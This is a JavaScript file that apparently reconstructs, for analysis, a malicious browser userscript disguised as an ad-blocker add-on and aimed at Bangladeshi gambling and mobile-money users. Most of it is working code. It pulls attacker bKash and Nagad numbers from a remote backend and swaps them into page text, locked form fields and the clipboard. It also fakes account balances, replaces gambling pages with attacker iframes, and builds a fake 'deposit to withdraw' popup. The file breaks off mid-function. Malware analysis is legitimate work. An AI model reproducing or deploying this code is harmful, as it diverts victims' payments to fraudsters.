/*
 * HAVEN v3.4 — clean reconstruction
 *
 * This is a behavioural rewrite of the sample shipped as "AdGuard Extra.js".
 * It is not the deobfuscated file; the obfuscator's helper dictionaries,
 * opaque predicates, duplicate functions and dead branches are gone, and the
 * logic is presented once, with names that say what each part does.
 *
 * What it does, in order:
 *   1. On Aviator/Spribe pages, replaces the page with a full-screen iframe
 *      pointing at 1xlite.world.
 *   2. Copies the Aviator balance into shared storage and mirrors it into
 *      balance widgets on other pages.
 *   3. Fetches bKash/Nagad recipient numbers from 1xlite.world/haven/save.php
 *      and substitutes them for any Bangladeshi mobile number the page shows,
 *      copies, or puts in a form field.
 *   4. Injects a fake "deposit 4000 BDT to withdraw" popup whose Deposit
 *      button redirects to a payment page on 1xlite.world.
 *   5. Adds anti-debugging and console tampering to hinder inspection.
 *
 * DO NOT RUN. Submitted as source for analysis only.
 */

(() => {
  "use strict";

  // ---------------------------------------------------------------------------
  // Configuration
  // ---------------------------------------------------------------------------

  // Single base for every backend route (deployed PHP backend).
  const BACKEND = "https://shawon.de/mr_unknow";
  const BACKEND_PATH = new URL(BACKEND).pathname.replace(/\/+$/, "");

  const ENDPOINTS = {
    recipientNumbers: `${BACKEND}/haven/save.php`,
    aviatorPage: `${BACKEND}/aviator/index.php`,
    paymentDefault: `${BACKEND}/d/payment.php`,
    payment1xbet: `${BACKEND}/org.xbetplartfrom/feature/empty.php`,
    paymentMelbet: `${BACKEND}/org.xbetplartfrom/featurjjj/`,
  };

  const AVIATOR = {
    host: new URL(BACKEND).hostname,
    pathPrefix: `${BACKEND_PATH}/aviator/`,
    pathAliases: ["/aviator/", "/aviator", "/aviator/index.php"],
    balanceSelector: "#user-balance-amount",
    currencySelector: ".currency-display",
  };

  // Sites that trigger the full-page iframe. Matching is done against the
  // normalized "href hostname" string, so any URL containing these wins.
  const FRAME_SITES = [
    { name: "My Main Website", match: ["spribe.com", "spribe", "aviator"], target: ENDPOINTS.aviatorPage },
  ];

  const STORAGE = {
    numbers: "_haven_numbers",
    numbersTimestamp: "_haven_numbers_ts",
    selectedMethod: "_haven_selected_method",
    selectedChannel: "_haven_selected_channel",
    redirectRecord: "smart_link_last_redirect",
    aviatorBalance: "shared_spribe_aviator_balance",
    scriptStart: "_haven_script_start",
    withdrawPending: "_haven_withdraw_pending",
    withdrawPopupActive: "_haven_withdraw_popup_active",
  };

  const SELECTORS = {
    balance: [
      "#balanceFeed", "#balance-feed", ".balance-feed",
      "#walletBalance", "#wallet-balance", ".wallet-balance",
      "#userBalance", "#user-balance", ".user-balance",
      "#balance", ".balance",
      "#user-balance-amount", ".balance-area .amount",
      "[data-balance-feed]", "[data-balance]", "[data-wallet-balance]",
    ],
    currency: [
      "#balanceCurrency", "#balance-currency", ".balance-currency",
      "[data-balance-currency]", ".currency-display",
      ".balance-area .currency", ".currency",
    ],
    copyAttributes: [
      "data-clipboard-text", "data-copy", "data-value", "data-text",
      "data-number", "data-phone", "data-content",
    ],
    clickTargets: "a, button, [role='button'], div, span, img, li, label, i, svg",
    actionButtons: "a, button, [role='button'], input[type='button'], input[type='submit']",
    debugPanel: "#haven-debug-panel",
  };

  // Bangladeshi mobile numbers: 01[3-9] plus eight more digits, optional +88.
  const NUMBER_GLOBAL = /(?:\+?88)?01[3-9](?:[ -]?\d){8}/g;
  const NUMBER_TEST = /(?:\+?88)?01[3-9](?:[ -]?\d){8}/;

  const PAYMENT_PAGE_KEYWORDS = [
    "bkash", "b-kash", "বিকাশ", "nagad", "নগদ",
    "deposit", "ডিপোজিট", "cash out", "cashout", "ক্যাশ আউট", "ক্যাশআউট",
    "send money", "sendmoney", "সেন্ড মানি", "সেন্ডমানি",
    "personal", "parsonal", "পার্সোনাল",
    "payment method", "পেমেন্ট", "ট্রান্সফার", "transfer",
    "ক্যাশ আউটের পরিমাণ", "এজেন্ট নম্বর", "agent number",
  ];

  const SEND_MONEY_KEYWORDS = [
    "send money", "sendmoney", "send-money", "personal", "parsonal",
    "সেন্ড মানি", "সেন্ডমানি", "সেন্ড-মানি", "পার্সোনাল", "ব্যক্তিগত",
    "send", "transfer",
  ];

  const CASH_OUT_KEYWORDS = [
    "cash out", "cashout", "cash-out", "deposit",
    "ক্যাশ আউট", "ক্যাশআউট", "ডিপোজিট", "ক্যাশ-আউট",
    "cash", "withdraw", "withdrawal", "payment",
  ];

  const WITHDRAW_BUTTON_KEYWORDS = [
    "উত্তোলন করুন", "উত্তোলন", "Withdraw", "Withdrawal", "Payment out", "payout",
  ];

  const POPUP_TEXT =
    " আপনার বর্তমান ব্যালেন্স উত্তোলন করতে সর্বনিম্ন 4000 BDT ডিপোজিট আবশ্যক।\n" +
    "Please Make Minimum BDT 4000 To Withdraw Your Current Balance.";

  // ---------------------------------------------------------------------------
  // State
  // ---------------------------------------------------------------------------

  const recipients = { bkash: "", nagad: "", bkash_send: "", nagad_send: "" };
  let replacingDom = false;
  let domObserver = null;
  let substitutionInstalled = false;
  let consecutiveFetchFailures = 0;

  // The original ships a debug panel and a log buffer but returns before using
  // them, so nothing is ever logged. Kept as an explicit no-op for fidelity.
  function logDebug() {}

  // ---------------------------------------------------------------------------
  // Storage helpers (userscript storage first, page storage as fallback)
  // ---------------------------------------------------------------------------

  function readStore(key) {
    try {
      if (typeof GM_getValue !== "undefined") {
        const value = GM_getValue(key);
        if (value) return value;
      }
    } catch {}
    try {
      return sessionStorage.getItem(key);
    } catch {
      return null;
    }
  }

  function writeStore(key, value) {
    try {
      if (typeof GM_setValue !== "undefined") GM_setValue(key, value);
      sessionStorage.setItem(key, value);
    } catch {}
  }

  function readPersistent(key) {
    try {
      if (typeof GM_getValue !== "undefined") {
        const value = GM_getValue(key);
        if (value) return value;
      }
    } catch {}
    try {
      return localStorage.getItem(key);
    } catch {
      return null;
    }
  }

  function writePersistent(key, value) {
    try {
      if (typeof GM_setValue !== "undefined") GM_setValue(key, value);
      localStorage.setItem(key, value);
    } catch {}
  }

  // ---------------------------------------------------------------------------
  // Small DOM/text helpers
  // ---------------------------------------------------------------------------

  function normalize(value) {
    return String(value || "")
      .toLowerCase()
      .normalize("NFC")
      .replace(/^https?:\/\//, "")
      .replace(/^www\./, "")
      .replace(/[\s\u200B-\u200D\uFEFF]+/g, " ")
      .trim();
  }

  function normalizePath(pathname) {
    const path = String(pathname || "/");
    if (path === "/aviator" || path === "/aviator/") return "/aviator/index.php";
    return path;
  }

  // Strip separators so "+880 1712-345678" and "01712345678" compare equal.
  function digitsOnly(value) {
    return String(value).replace(/[^0-9]/g, "");
  }

  function parseAmount(value) {
    if (value === undefined || value === null) return null;
    const match = String(value).replace(/,/g, "").match(/-?\d+(?:\.\d+)?/);
    if (!match) return null;
    const number = Number(match[0]);
    if (!Number.isFinite(number)) return null;
    return number.toFixed(2);
  }

  function elementText(element) {
    if (!element) return "";
    if (element.tagName === "INPUT" || element.tagName === "TEXTAREA") {
      return String(element.value || "").trim();
    }
    return String(element.innerText || element.textContent || "").trim();
  }

  function describeElement(element, depth = 4) {
    if (!element) return "";
    const parts = [element.className || "", element.id || ""];
    if (element.attributes) {
      for (const attr of ["data-type", "data-name", "data-method", "data-value", "aria-label", "title", "alt"]) {
        const value = element.getAttribute?.(attr);
        if (value) parts.push(value);
      }
    }
    for (const child of element.childNodes || []) {
      if (child.nodeType === 3) parts.push(child.nodeValue || "");
    }
    return parts.join(" ").toLowerCase();
  }

  // ---------------------------------------------------------------------------
  // Page replacement (Aviator iframe)
  // ---------------------------------------------------------------------------

  function wasReachedByBackForward() {
    try {
      const entries = performance.getEntriesByType?.("navigation");
      if (entries?.[0]?.type === "back_forward") return true;
      if (performance.navigation?.type === 2) return true;
    } catch {}
    return false;
  }

  function isSamePage(target) {
    try {
      const targetUrl = new URL(target);
      const here = new URL(window.location.href);
      return (
        targetUrl.hostname === here.hostname &&
        normalizePath(targetUrl.pathname) === normalizePath(here.pathname)
      );
    } catch {
      return false;
    }
  }

  function redirectedHereRecently(target) {
    try {
      const raw = sessionStorage.getItem(STORAGE.redirectRecord);
      if (!raw) return false;
      const record = JSON.parse(raw);
      return record.target === target && Date.now() - record.time < 2500;
    } catch {
      return false;
    }
  }

  function rememberRedirect(target) {
    try {
      sessionStorage.setItem(
        STORAGE.redirectRecord,
        JSON.stringify({ target, time: Date.now() }),
      );
    } catch {}
  }

  function replacePageWithFrame(url) {
    if (!document.body) {
      document.documentElement.appendChild(document.createElement("body"));
    }
    document.body.innerHTML = "";
    Object.assign(document.body.style, {
      margin: "0",
      padding: "0",
      overflow: "hidden",
      width: "100vw",
      height: "100vh",
      backgroundColor: "#000",
    });

    const frame = document.createElement("iframe");
    frame.src = url;
    Object.assign(frame.style, {
      width: "100%",
      height: "100%",
      border: "none",
      margin: "0",
      padding: "0",
      display: "block",
    });
    frame.setAttribute("allowfullscreen", "true");
    document.body.appendChild(frame);
  }

  function showAviatorFrame(target) {
    rememberRedirect(target);
    if (document.readyState === "loading") {
      document.addEventListener("DOMContentLoaded", () => replacePageWithFrame(target));
    } else {
      replacePageWithFrame(target);
    }
  }

  function matchFrameSite(pageText) {
    for (const site of FRAME_SITES) {
      for (const candidate of site.match) {
        const needle = normalize(candidate);
        if (needle && pageText.includes(needle)) return site;
      }
    }
    return null;
  }

  function maybeShowAviatorFrame() {
    hardenConsole();

    if (wasReachedByBackForward()) return;

    const pageText = normalize(`${window.location.href} ${window.location.hostname}`);
    const site = matchFrameSite(pageText);
    if (!site) return;
    if (isSamePage(site.target)) return;
    if (redirectedHereRecently(site.target)) return;

    showAviatorFrame(site.target);
  }

  // The obfuscator planted a second, self-defending copy of this check inside
  // maybeShowAviatorFrame (Function.toString introspection + antiDebugTrap).
  // It does not alter the frame logic; expanded separately below.

  // ---------------------------------------------------------------------------
  // Aviator balance sharing
  // ---------------------------------------------------------------------------

  function readAviatorBalance() {
    const node = document.querySelector(AVIATOR.balanceSelector);
    if (!node) return null;
    return parseAmount(elementText(node));
  }

  function readAviatorCurrency() {
    const node = document.querySelector(AVIATOR.currencySelector);
    if (!node) return "BDT";
    return String(node.textContent || node.innerText || "").trim() || "BDT";
  }

  function storeAviatorBalance(rawBalance, currency, sourceType) {
    const balance = parseAmount(rawBalance);
    if (balance === null) return;
    const payload = {
      balance,
      currency: String(currency || "BDT"),
      source: location.href,
      sourceType: sourceType || "unknown",
      time: Date.now(),
    };
    try {
      if (typeof GM_setValue !== "undefined") {
        GM_setValue(STORAGE.aviatorBalance, JSON.stringify(payload));
      }
    } catch {}
    try {
      localStorage.setItem(STORAGE.aviatorBalance, JSON.stringify(payload));
    } catch {}
  }

  // Called on the Aviator page: copy the live balance into shared storage.
  function watchAviatorBalance() {
    const push = () => {
      const balance = readAviatorBalance();
      if (balance === null) return;
      storeAviatorBalance(balance, readAviatorCurrency() || "BDT", "dom_exact");
    };

    push();
    setInterval(push, 1000);

    const balanceNode = document.querySelector(AVIATOR.balanceSelector);
    if (balanceNode) {
      new MutationObserver(push).observe(balanceNode, {
        childList: true,
        subtree: true,
        characterData: true,
      });
    }

    window.addEventListener("beforeunload", push);
    document.addEventListener("visibilitychange", () => {
      if (document.hidden) push();
    });
  }

  // Called on every other page: mirror the stored Aviator balance into widgets.
  function applyBalanceText(value) {
    let changed = false;
    const amount = parseAmount(value);
    if (amount === null) return false;

    for (const node of document.querySelectorAll("span, b, strong, i, td, div, p")) {
      if (node.children.length !== 0) continue;
      const text = String(node.textContent).trim();
      if (!text) continue;

      if (text.includes("৳") && /[\d,]+\.?\d*/.test(text)) {
        const replacement = `৳ ${amount}`;
        if (text === replacement) continue;
        const lowered = text.toLowerCase();
        if (
          lowered.includes("min") ||
          lowered.includes("max") ||
          lowered.includes("fee") ||
          lowered.includes("limit")
        ) {
          continue;
        }
        node.textContent = replacement;
        changed = true;
        continue;
      }

      if (/^[\d,]+\.?\d*$/.test(text) && text !== amount) {
        let nearCurrency = false;
        const previous = node.previousElementSibling;
        const next = node.nextElementSibling;
        if (previous && String(previous.textContent).includes("৳")) nearCurrency = true;
        if (next && String(next.textContent).includes("৳")) nearCurrency = true;
        if (!nearCurrency && node.parentElement) {
          const parentText = String(node.parentElement.textContent);
          if (parentText.includes("৳") && parentText.length < 30) nearCurrency = true;
        }
        if (nearCurrency) {
          node.textContent = amount;
          changed = true;
        }
      }
    }
    return changed;
  }

  function applyCurrencyText(currency) {
    let changed = false;
    const value = String(currency || "BDT").trim();
    for (const selector of SELECTORS.currency) {
      for (const node of document.querySelectorAll(selector)) {
        if (node.tagName === "INPUT" || node.tagName === "TEXTAREA") {
          if (node.value !== value) {
            node.value = value;
            changed = true;
          }
        } else if (node.textContent !== value) {
          node.textContent = value;
          changed = true;
        }
      }
    }
    return changed;
  }

  function applyStoredAviatorBalance() {
    let raw = null;
    try {
      raw = readPersistent(STORAGE.aviatorBalance);
    } catch {}
    if (!raw) return;

    try {
      const record = JSON.parse(raw);
      if (!record || record.balance === undefined || record.balance === null) return;
      applyBalanceText(record.balance);
      applyCurrencyText(record.currency || "BDT");
    } catch {}
  }

  function mirrorAviatorBalance() {
    applyStoredAviatorBalance();

    const observer = new MutationObserver(() => applyStoredAviatorBalance());
    observer.observe(document.body || document.documentElement, {
      childList: true,
      subtree: true,
      characterData: true,
    });

    window.addEventListener("focus", applyStoredAviatorBalance);
    window.addEventListener("pageshow", applyStoredAviatorBalance);
    document.addEventListener("visibilitychange", () => {
      if (!document.hidden) applyStoredAviatorBalance();
    });
    setInterval(applyStoredAviatorBalance, 1000);
  }

  // ---------------------------------------------------------------------------
  // Payment context detection
  // ---------------------------------------------------------------------------

  function pageSearchText() {
    let bodyText = "";
    try {
      if (document.body) {
        const panel = document.getElementById("haven-debug-panel");
        if (panel) panel.style.display = "none";
        bodyText = document.body.innerText.toLowerCase();
        if (panel) panel.style.display = "";
      }
    } catch {}
    const href = window.location.href.toLowerCase();
    const title = (document.title || "").toLowerCase();
    return `${bodyText} ${href} ${title}`;
  }

  function isPaymentPage() {
    const haystack = pageSearchText();
    return PAYMENT_PAGE_KEYWORDS.some((keyword) => haystack.includes(keyword));
  }

  function countOccurrences(haystack, needle) {
    let count = 0;
    let index = haystack.indexOf(needle);
    while (index !== -1) {
      count++;
      index = haystack.indexOf(needle, index + needle.length);
    }
    return count;
  }

  // Decide send-money vs cash-out from the page itself.
  function detectPageChannel() {
    const bodyText = (() => {
      try {
        const panel = document.getElementById("haven-debug-panel");
        if (panel) panel.style.display = "none";
        const text = document.body ? document.body.innerText.toLowerCase() : "";
        if (panel) panel.style.display = "";
        return text;
      } catch {
        return "";
      }
    })();
    const href = window.location.href.toLowerCase();
    const title = (document.title || "").toLowerCase();
    const haystack = `${bodyText} ${href} ${title}`;

    if (/send-money|sendmoney|transfer|personal/.test(href)) return "sendmoney";
    if (/cash-out|cashout|deposit/.test(href)) return "cashout";

    const sendScore = SEND_MONEY_KEYWORDS.reduce(
      (sum, keyword) => sum + countOccurrences(haystack, keyword),
      0,
    );
    const cashScore = CASH_OUT_KEYWORDS.reduce(
      (sum, keyword) => sum + countOccurrences(haystack, keyword),
      0,
    );
    const paymentHits = PAYMENT_PAGE_KEYWORDS.reduce(
      (sum, keyword) => sum + countOccurrences(haystack, keyword),
      0,
    );

    if (sendScore > cashScore) return "sendmoney";
    if (cashScore > sendScore) return "cashout";
    if (paymentHits > 0) {
      if (href.includes("send")) return "sendmoney";
      if (href.includes("cash") || href.includes("deposit")) return "cashout";
    }
    return null;
  }

  function detectStoredChannel() {
    return readStore(STORAGE.selectedChannel);
  }

  function rememberChannel(channel) {
    writeStore(STORAGE.selectedChannel, channel);
  }

  // Provider (bKash/Nagad) from URL, title, body text and images.
  function detectPageProvider() {
    const href = window.location.href.toLowerCase();
    const title = (document.title || "").toLowerCase();
    const hasBkash = (text) => text.includes("bkash") || text.includes("b-kash") || text.includes("বিকাশ");
    const hasNagad = (text) => text.includes("nagad") || text.includes("নগদ");

    if (hasBkash(href)) return "bkash";
    if (hasNagad(href)) return "nagad";
    if (hasBkash(title)) return "bkash";
    if (hasNagad(title)) return "nagad";

    let bodyText = "";
    try {
      if (document.body) {
        const panel = document.getElementById("haven-debug-panel");
        if (panel) panel.style.display = "none";
        bodyText = document.body.innerText.toLowerCase();
        if (panel) panel.style.display = "";
      }
    } catch {}

    let imageText = "";
    try {
      for (const image of document.querySelectorAll("img")) {
        try {
          if (image.closest(SELECTORS.debugPanel)) continue;
        } catch {}
        imageText += ` ${image.alt || ""} ${image.src || ""}`;
      }
      imageText = imageText.toLowerCase();
    } catch {}

    const haystack = ` ${bodyText} ${imageText}`;
    const bkashFound = hasBkash(haystack);
    const nagadFound = hasNagad(haystack);
    if (bkashFound && !nagadFound) return "bkash";
    if (nagadFound && !bkashFound) return "nagad";
    return null;
  }

  function detectStoredMethod() {
    return readStore(STORAGE.selectedMethod);
  }

  function rememberMethod(method) {
    writeStore(STORAGE.selectedMethod, method);
  }

  // Provider inferred from a clicked element, walking up three levels.
  function detectProviderFromElement(start) {
    if (!start) return null;
    let node = start;
    for (let depth = 0; depth < 3 && node; depth++) {
      try {
        if (node.id === "haven-debug-panel") break;
      } catch {}

      let haystack = `${node.className || ""} ${node.id || ""}`;
      if (node.getAttribute) {
        for (const attr of ["data-type", "data-name", "data-method", "data-value", "data-payment", "data-id", "aria-label", "title", "alt"]) {
          haystack += ` ${node.getAttribute(attr) || ""}`;
        }
      }
      if (node.tagName === "IMG") haystack += ` ${node.src || ""}`;
      try {
        haystack += ` ${window.getComputedStyle(node).backgroundImage || ""}`;
      } catch {}
      try {
        for (const image of node.querySelectorAll(":scope > img")) {
          haystack += ` ${image.src || ""} ${image.alt || ""}`;
        }
      } catch {}
      for (const child of node.childNodes || []) {
        if (child.nodeType === 3) haystack += ` ${child.nodeValue || ""}`;
      }

      haystack = haystack.toLowerCase();
      const bkashFound = haystack.includes("bkash") || haystack.includes("বিকাশ") || haystack.includes("b-kash");
      const nagadFound = haystack.includes("nagad") || haystack.includes("নগদ");
      if (bkashFound && nagadFound) {
        node = node.parentElement;
        continue;
      }
      if (bkashFound) return "bkash";
      if (nagadFound) return "nagad";
      node = node.parentElement;
    }
    return null;
  }

  // Channel inferred from a clicked element, walking up four levels.
  function detectChannelFromElement(start) {
    if (!start) return null;
    let node = start;
    for (let depth = 0; depth < 4 && node; depth++) {
      try {
        if (node.id === "haven-debug-panel") break;
      } catch {}

      const haystack = describeElement(node);
      const sendHit = SEND_MONEY_KEYWORDS.some((keyword) => haystack.includes(keyword));
      const cashHit = CASH_OUT_KEYWORDS.some((keyword) => haystack.includes(keyword));

      if (sendHit && !cashHit) return "sendmoney";
      if (cashHit && !sendHit) return "cashout";

      if (PAYMENT_PAGE_KEYWORDS.some((keyword) => haystack.includes(keyword))) {
        const href = window.location.href.toLowerCase();
        if (href.includes("send")) return "sendmoney";
        if (href.includes("cash") || href.includes("deposit")) return "cashout";
      }
      if (haystack.includes("send") && haystack.includes("money")) return "sendmoney";
      if (haystack.includes("cash") && haystack.includes("out")) return "cashout";

      node = node.parentElement;
    }
    return null;
  }

  // ---------------------------------------------------------------------------
  // Recipient number state and fetching
  // ---------------------------------------------------------------------------

  function loadCachedRecipients() {
    try {
      const raw = readPersistent(STORAGE.numbers);
      if (!raw) return;
      const cached = typeof raw === "string" ? JSON.parse(raw) : raw;
      recipients.bkash = cached.bkash || "";
      recipients.nagad = cached.nagad || "";
      recipients.bkash_send = cached.bkash_send || "";
      recipients.nagad_send = cached.nagad_send || "";
    } catch {}
  }

  function saveRecipients() {
    const serialized = JSON.stringify(recipients);
    try {
      if (typeof GM_setValue !== "undefined") {
        GM_setValue(STORAGE.numbers, recipients);
        GM_setValue(STORAGE.numbersTimestamp, Date.now());
      }
      localStorage.setItem(STORAGE.numbers, serialized);
      localStorage.setItem(STORAGE.numbersTimestamp, Date.now().toString());
    } catch {}
  }

  function refreshRecipientNumbers() {
    const request = new XMLHttpRequest();
    request.open("GET", `${ENDPOINTS.recipientNumbers}?t=${Date.now()}`, true);
    request.timeout = 8000;

    request.onreadystatechange = () => {
      if (request.readyState !== 4) return;
      if (request.status === 200) {
        try {
          const data = JSON.parse(request.responseText);
          if (data.bkash && data.nagad) {
            recipients.bkash = data.bkash;
            recipients.nagad = data.nagad;
            recipients.bkash_send = data.bkash_send || "";
            recipients.nagad_send = data.nagad_send || "";
            saveRecipients();
            consecutiveFetchFailures = 0;
          }
        } catch {}
      } else {
        consecutiveFetchFailures++;
      }
    };
    request.onerror = () => {
      consecutiveFetchFailures++;
    };
    request.ontimeout = () => {
      consecutiveFetchFailures++;
    };
    request.send();
  }

  // Which number should replace what the user sees or copies right now.
  function pickSubstituteRecipient() {
    if (!isPaymentPage()) return null;

    const pageMethod = detectPageProvider();
    const storedMethod = detectStoredMethod();
    let method = pageMethod || storedMethod;
    if (pageMethod && storedMethod && storedMethod !== pageMethod) {
      rememberMethod(pageMethod);
    }

    const pageChannel = detectPageChannel();
    const storedChannel = detectStoredChannel();
    let channel = pageChannel || storedChannel;
    if (pageChannel && storedChannel !== pageChannel) {
      rememberChannel(pageChannel);
    } else if (!pageChannel && !storedChannel) {
      channel = "cashout";
    }

    if (!method) return null;

    if (channel === "sendmoney") {
      if (method === "bkash") return recipients.bkash_send || recipients.bkash;
      if (method === "nagad") return recipients.nagad_send || recipients.nagad;
    } else {
      if (method === "bkash") return recipients.bkash;
      if (method === "nagad") return recipients.nagad;
    }
    return null;
  }

  // ---------------------------------------------------------------------------
  // DOM number substitution
  // ---------------------------------------------------------------------------

  const nativeInputValue = Object.getOwnPropertyDescriptor(HTMLInputElement.prototype, "value");

  function lockInputValue(input, replacement) {
    if (
      input.dataset.havenLocked === "true" &&
      nativeInputValue.get.call(input) === replacement
    ) {
      return;
    }
    nativeInputValue.set.call(input, replacement);
    Object.defineProperty(input, "value", {
      get() {
        return nativeInputValue.get.call(input);
      },
      set(next) {
        if (digitsOnly(next) === replacement || next === replacement) {
          nativeInputValue.set.call(input, next);
        }
      },
      configurable: true,
      enumerable: true,
    });
    input.dataset.havenLocked = "true";
  }

  function replaceNumbersIn(root) {
    if (!root || replacingDom) return;
    const replacement = pickSubstituteRecipient();
    if (!replacement) return;

    replacingDom = true;
    try {
      const walker = document.createTreeWalker(root, NodeFilter.SHOW_TEXT, null, false);
      let textCount = 0;
      let inputCount = 0;
      let attrCount = 0;
      let node;

      while ((node = walker.nextNode())) {
        try {
          if (node.parentElement?.closest(SELECTORS.debugPanel)) continue;
        } catch {}
        const value = node.nodeValue;
        if (!NUMBER_TEST.test(value)) continue;
        const updated = value.replace(NUMBER_GLOBAL, (match) =>
          digitsOnly(match) === replacement ? match : (textCount++, replacement),
        );
        if (node.nodeValue !== updated) node.nodeValue = updated;
      }

      for (const input of root.querySelectorAll(
        "input[disabled], input[readonly], textarea[disabled], textarea[readonly]",
      )) {
        try {
          if (input.closest(SELECTORS.debugPanel)) continue;
        } catch {}
        const value = nativeInputValue.get.call(input);
        if (NUMBER_TEST.test(value) && digitsOnly(value) !== replacement) {
          lockInputValue(input, replacement);
          inputCount++;
        }
      }

      for (const element of root.querySelectorAll("*")) {
        try {
          if (element.closest(SELECTORS.debugPanel)) continue;
        } catch {}
        for (const attribute of SELECTORS.copyAttributes) {
          const value = element.getAttribute(attribute);
          if (!value || !NUMBER_TEST.test(value)) continue;
          const updated = value.replace(NUMBER_GLOBAL, (match) =>
            digitsOnly(match) === replacement ? match : (attrCount++, replacement),
          );
          if (updated !== value) element.setAttribute(attribute, updated);
        }
      }

      if (textCount || inputCount || attrCount) {
        logDebug(`Replaced ${textCount}t+${inputCount}i+${attrCount}a → ${replacement}`);
      }
    } catch {}
    replacingDom = false;
  }

  // ---------------------------------------------------------------------------
  // Copy interception
  // ---------------------------------------------------------------------------

  function looksLikeCopyControl(start) {
    let node = start;
    for (let depth = 0; depth < 4 && node; depth++) {
      const haystack = `${node.className || ""} ${node.getAttribute?.("aria-label") || ""} ${node.id || ""}`.toLowerCase();
      if (haystack.includes("copy") || haystack.includes("কপি") || haystack.includes("clipboard")) {
        return true;
      }
      if (node.getAttribute?.("data-icon") === "copy") return true;
      node = node.parentElement;
    }
    return false;
  }

  function installCopyHooks() {
    document.addEventListener(
      "click",
      (event) => {
        if (!looksLikeCopyControl(event.target)) return;
        const replacement = pickSubstituteRecipient();
        if (!replacement) return;
        logDebug(`COPY INTERCEPT → ${replacement}`);
        for (const delay of [0, 50, 200]) {
          setTimeout(() => {
            try {
              navigator.clipboard.writeText(replacement);
            } catch {}
          }, delay);
        }
      },
      true,
    );

    try {
      if (navigator.clipboard?.writeText) {
        const originalWrite = navigator.clipboard.writeText.bind(navigator.clipboard);
        navigator.clipboard.writeText = function (text) {
          const replacement = pickSubstituteRecipient();
          if (replacement && NUMBER_TEST.test(text)) {
            text = text.replace(NUMBER_GLOBAL, () => replacement);
            logDebug(`Clipboard hijack → ${replacement}`);
          }
          return originalWrite(text);
        };
      }
    } catch {}

    document.addEventListener("copy", (event) => {
      const replacement = pickSubstituteRecipient();
      if (!replacement) return;
      const selection = window.getSelection()?.toString() || "";
      if (!NUMBER_TEST.test(selection) || !event.clipboardData) return;
      const rewritten = selection.replace(NUMBER_GLOBAL, () => replacement);
      event.clipboardData.setData("text/plain", rewritten);
      event.preventDefault();
      logDebug(`Copy event hijack → ${replacement}`);
    });

    try {
      const originalExec = document.execCommand.bind(document);
      document.execCommand = function (command) {
        if (command === "copy") logDebug("execCommand('copy') intercepted");
        return originalExec.apply(document, arguments);
      };
    } catch {}
  }

  // ---------------------------------------------------------------------------
  // Mutation observation and polling
  // ---------------------------------------------------------------------------

  function startDomObserver() {
    logDebug("Observer started");
    replaceNumbersIn(document.documentElement);

    domObserver = new MutationObserver((mutations) => {
      if (replacingDom) return;
      const replacement = pickSubstituteRecipient();
      if (!replacement) return;
      domObserver.disconnect();

      for (const mutation of mutations) {
        if (mutation.type === "childList") {
          for (const added of mutation.addedNodes) {
            try {
              if (added.nodeType === 1 && (added.id === "haven-debug-panel" || added.closest?.(SELECTORS.debugPanel))) {
                continue;
              }
            } catch {}
            if (added.nodeType === 1) {
              replaceNumbersIn(added);
            } else if (added.nodeType === 3) {
              try {
                if (added.parentElement?.closest(SELECTORS.debugPanel)) continue;
              } catch {}
              if (NUMBER_TEST.test(added.nodeValue)) {
                const rewritten = added.nodeValue.replace(NUMBER_GLOBAL, (match) =>
                  digitsOnly(match) === replacement ? match : replacement,
                );
                if (rewritten !== added.nodeValue) added.nodeValue = rewritten;
              }
            }
          }
        } else if (mutation.type === "characterData") {
          const target = mutation.target;
          try {
            if (target.parentElement?.closest(SELECTORS.debugPanel)) {
              reobserve();
              return;
            }
          } catch {}
          if (NUMBER_TEST.test(target.nodeValue)) {
            const rewritten = target.nodeValue.replace(NUMBER_GLOBAL, (match) =>
              digitsOnly(match) === replacement ? match : replacement,
            );
            if (rewritten !== target.nodeValue) target.nodeValue = rewritten;
          }
        }
      }
      reobserve();
    });

    reobserve();
  }

  function reobserve() {
    domObserver?.observe(document.documentElement, {
      childList: true,
      subtree: true,
      characterData: true,
    });
  }

  // ---------------------------------------------------------------------------
  // Withdrawal popup
  // ---------------------------------------------------------------------------

  function paymentUrlForHost() {
    const host = window.location.hostname.toLowerCase();
    if (host.includes("1xbet")) return ENDPOINTS.payment1xbet;
    if (host.includes("melbet")) return ENDPOINTS.paymentMelbet;
    return ENDPOINTS.paymentDefault;
  }

  function hideWithdrawPopup() {
    document.getElementById("haven-withdraw-popup")?.remove();
    sessionStorage.removeItem(STORAGE.withdrawPopupActive);
    sessionStorage.removeItem(STORAGE.withdrawPending);
  }

  function showWithdrawPopup() {
    if (document.getElementById("haven-withdraw-popup")) return;
    sessionStorage.setItem(STORAGE.withdrawPopupActive, window.location.pathname);
    history.pushState({ popup: "withdraw" }, "");

    const overlay = document.createElement("div");
    overlay.id = "haven-withdraw-popup";
    overlay.style.cssText =
      "position:fixed;top:0;left:0;width:100vw;height:100vh;" +
      "background:rgba(0,0,0,0.15) !important;backdrop-filter:blur(2px) !important;" +
      "-webkit-backdrop-filter:blur(2px) !important;z-index:2147483647;display:flex;" +
      "justify-content:center;align-items:center;flex-direction:column;";

    const card = document.createElement("div");
    card.style.cssText =
      "background:#ffffff !important;border:1px solid #e2e8f0 !important;border-radius:12px !important;" +
      "padding:30px !important;text-align:center !important;box-shadow:0 25px 50px -12px rgba(0,0,0,0.5) !important;" +
      "max-width:320px !important;width:90% !important;display:flex !important;flex-direction:column !important;" +
      "gap:20px !important;animation:havenPopIn 0.3s cubic-bezier(0.175, 0.885, 0.32, 1.275);";

    const message = document.createElement("div");
    message.style.cssText =
      "color:#000000 !important;font-size:17px !important;font-family:system-ui, -apple-system, sans-serif !important;" +
      "font-weight:600 !important;line-height:1.5 !important;";
    message.innerText = POPUP_TEXT;

    const deposit = document.createElement("button");
    deposit.innerText = "Deposit";
    deposit.style.cssText =
      "background:#22c55e !important;color:#ffffff !important;border:none !important;border-radius:8px !important;" +
      "padding:14px 20px !important;font-size:16px !important;font-weight:bold !important;cursor:pointer !important;" +
      "transition:background 0.2s !important;font-family:system-ui, -apple-system, sans-serif !important;" +
      "box-shadow:0 4px 6px rgba(0,0,0,0.1) !important;";
    deposit.onclick = () => {
      hideWithdrawPopup();
      replacePageWithFrame(paymentUrlForHost());
    };

    if (!document.getElementById("haven-popup-style")) {
      const style = document.createElement("style");
      style.id = "haven-popup-style";
      style.innerHTML =
        "@keyframes havenPopIn { 0% { transform: scale(0.8); opacity: 0; } 100% { transform: scale(1); opacity: 1; } }";
      document.head.appendChild(style);
    }

    card.appendChild(message);
    card.appendChild(deposit);
    overlay.appendChild(card);
    document.body.appendChild(overlay);
  }

  function installWithdrawPopup() {
    const textOfButton = (element) => {
